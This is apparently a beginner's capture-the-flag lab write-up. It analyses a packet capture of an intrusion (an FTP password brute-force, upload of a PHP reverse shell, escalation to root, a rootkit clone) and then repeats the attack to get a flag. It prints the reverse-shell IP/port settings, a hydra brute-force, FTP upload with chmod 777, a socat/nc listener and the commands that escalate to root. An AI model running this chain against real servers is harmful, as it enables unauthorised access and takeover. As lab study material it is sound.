# h4cked
This lab focuses on analyze the .pcap to find the way that hacker go into server machine and do the same way the hacker do to get flag.txt.

#### My Investigation
##### Task 1
I did a quick look at this pcap file and spotted most of this file is in TCP and FTP protocol.
![h4cked](images/ftp-login.png)
When filter all FTP traffic i found many login request in user "jenny" from IP 
"192.168.0.147" then look at packet 394,395  is the time that hacker successful login to jenny the password is "password123".

Next review what hacker do when he in user jenny and the important thing i found is he check current path it "/var/www/html" it is a path of web server and he upload "shell.php" to web server and run chmod 777 shell.php to make anyone can execute in web.

I want to know what is inside shell.php? then i filter ftp-data to find the packet that hacker upload shell.php to web server.

Then click Analyze -> follow -> tcp stream to see code.
This code came from "http://pentestmonkey.net/tools/php-reverse-shell".
From my understanding the code will make the target server create an outbound TCP connection back to the attacker's listening IP and port.
When i know code is about TCP then i filter all of TCP traffic and follow the tcp stream.
In the stream you will found the log of connection that hacker do.

```shell
whoami

www-data
$ 
ls -la          // see all of directory and file in the server

python3 -c 'import pty; pty.spawn("/bin/bash")' // this is command that spawn new tty shell

www-data@wir3:/$  // here I know the hostname of the target server is "wir3"

su jenny            // upgrade to jenny
Password: 
password123

jenny@wir3:/$ 

sudo -l              //see what this user can do
[sudo] password for jenny: 
password123


Matching Defaults entries for jenny on wir3:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User jenny may run the following commands on wir3:
    (ALL : ALL) ALL              // mean this user can do all
jenny@wir3:/$ 

sudo su             // upgrade to root
root@wir3:/# 

whoami
root

root@wir3:/# 
cd
root@wir3:~# 
git clone https://github.com/f0rb1dd3n/Reptile.git          // clone github project name "Reptile" 
```

##### Task 2
Here i need to find the flag.txt inside /root/Reptile directory in server by do the similar way hacker do.

First hacker has change jenny password.I use "hydra" tool from Van Hauser to brute-force jenny new ftp password.
![h4cked](images/hydra.png)

Next lab will give hints to change important value in shell.php.
Look back to the file and you will see.
```shell
set_time_limit (0);
$VERSION = "1.0";
$ip = '192.168.0.147';  // CHANGE THIS (e.g., your IP address)
$port = 80;         // CHANGE THIS
```
The $ip is your listener IP address that the target server will connect back to, and $port is the TCP port your listener is waiting on (e.g., 56123).
Change it and login to jenny by new password you got and do similar way to upload your new shell.php
```shell
ftp jenny@10.48.191.127

Password:987654321

!nano shell.php             // paste new edit shell.php 

binary          // switch to binary mode to send the file

put shell.php           // upload to web server

site chmod 777 shell.php             // make it can execute in web server
```
![h4cked](images/web.png)
Go to website and execute in path. (ERROR: Shell connection terminated) mean it can't connect to shell we need to create listener first.
```shell
socat TCP-LISTEN:56123,bind=192.168.131.66,range=10.48.191.127/32,fork STDOUT
//*note it can also use "nc -lvnp 56123" to create listener it have same result

// reload website and connection begin. Now do the same way that hacker do when login to TCP

python3 -c 'import pty; pty.spawn("/bin/bash")'

su jenny
Password:987654321

sudo su
Password for jenny: 987654321

cat /root/Reptile/flag.txt
// Flag: [REDACTED]
```

##### Lessons Learned
This was my first lab, so I ran "socat" instead of starting with nc -lvnp 56123. When nc failed earlier the real issue was my shell.php configuration i put the server IP instead of my IP
not a limitation of the lab.